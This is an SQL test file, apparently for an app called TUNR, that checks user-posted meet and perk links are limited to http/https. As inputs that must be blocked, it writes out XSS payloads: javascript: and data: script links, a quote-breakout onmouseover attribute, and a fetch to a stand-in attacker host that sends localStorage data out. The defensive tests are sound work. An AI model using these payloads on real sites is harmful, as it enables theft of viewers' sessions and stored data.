-- 176: links that other people tap must be web links (http/https). A meet's
-- "via Instagram" link (events.source_url) is written by the member who posts
-- the meet and shown as a link to everyone who opens it; a javascript: link
-- there would run in the viewer's TUNR session (their sign-in included).
begin;

select tests.user('ana');
select tests.user('boss', true, true);

-- Helper: what counts as a web link.
select tests.eq(public.web_link_ok('https://www.instagram.com/p/C0abc123/'), true, 'an Instagram post link is a web link');
select tests.eq(public.web_link_ok('http://oldsite.example/meet'), true, 'plain http is fine too');
select tests.eq(public.web_link_ok('javascript:alert(document.cookie)'), false, 'javascript: is not');
select tests.eq(public.web_link_ok('JavaScript:alert(1)'), false, 'in any case');
select tests.eq(public.web_link_ok(' javascript:alert(1)'), false, 'or after a space');
select tests.eq(public.web_link_ok('data:text/html,<script>alert(1)</script>'), false, 'data: is not');
select tests.eq(public.web_link_ok('vbscript:msgbox(1)'), false, 'vbscript: is not');
select tests.eq(public.web_link_ok('https://x.example/" onmouseover="alert(1)'), false, 'no quotes breaking out of an attribute');
select tests.eq(public.web_link_ok('https://x.example/<script>'), false, 'no markup');
select tests.eq(public.web_link_ok('https://x.example/a b'), false, 'no spaces');
select tests.eq(public.web_link_ok('https://'), false, 'a scheme alone isn''t a link');

-- A member's own meet.
select tests.login(tests.id('ana'));
select tests.fails($$ insert into public.events (title, created_by, start_at, source, source_url)
  values ('Sneaky meet', auth.uid(), now() + interval '2 days', 'instagram', 'javascript:alert(document.cookie)') $$,
  'events_source_url_web_link', 'a new meet''s source link can''t be a javascript: link');
select tests.fails($$ insert into public.events (title, created_by, start_at, source, source_url)
  values ('Sneaky meet', auth.uid(), now() + interval '2 days', 'instagram', 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==') $$,
  'events_source_url_web_link', 'or a data: link');

insert into public.events (id, title, created_by, start_at, source, source_url)
values ('00000000-0000-0000-0000-0000000001a1', 'Ana''s meet', auth.uid(), now() + interval '2 days', 'instagram', 'https://www.instagram.com/p/C0abc123/');
select tests.eq((select source_url from public.events where id = '00000000-0000-0000-0000-0000000001a1'),
  'https://www.instagram.com/p/C0abc123/', 'a real Instagram link is kept');

select tests.fails($$ update public.events set source_url = 'JAVASCRIPT:fetch(''//evil.example/''+localStorage.key(0))' where id = '00000000-0000-0000-0000-0000000001a1' $$,
  'events_source_url_web_link', 'the host can''t change it to a javascript: link later');
select tests.fails($$ update public.events set source_url = 'https://x.example/" onmouseover="alert(1)' where id = '00000000-0000-0000-0000-0000000001a1' $$,
  'events_source_url_web_link', 'or one with quotes in it');
update public.events set source_url = null where id = '00000000-0000-0000-0000-0000000001a1';
select tests.eq((select source_url from public.events where id = '00000000-0000-0000-0000-0000000001a1'), null::text, 'the link can be removed');
select tests.logout();

-- The server can't write one either (the Instagram import, found meets).
select tests.fails($$ update public.events set source_url = 'javascript:alert(1)' where id = '00000000-0000-0000-0000-0000000001a1' $$,
  'events_source_url_web_link', 'not even from the server');

-- A perk's "open the offer" link, shown to every member.
insert into public.partners (id, slug, name) values ('00000000-0000-0000-0000-0000000001b1', 'link-test-shop', 'Link Test Shop');
select tests.login(tests.id('boss'));
select tests.fails($$ insert into public.perks (partner_id, title, discount_text, redemption_type, url)
  values ('00000000-0000-0000-0000-0000000001b1', '10% off', '10% off', 'link', 'javascript:alert(1)') $$,
  'perks_url_web_link', 'a perk link can''t be a javascript: link');
insert into public.perks (partner_id, title, discount_text, redemption_type, url)
values ('00000000-0000-0000-0000-0000000001b1', '10% off', '10% off', 'link', 'https://shop.example/tunr');
select tests.ok(exists (select 1 from public.perks where url = 'https://shop.example/tunr'), 'a web link for a perk is fine');
select tests.logout();

rollback;
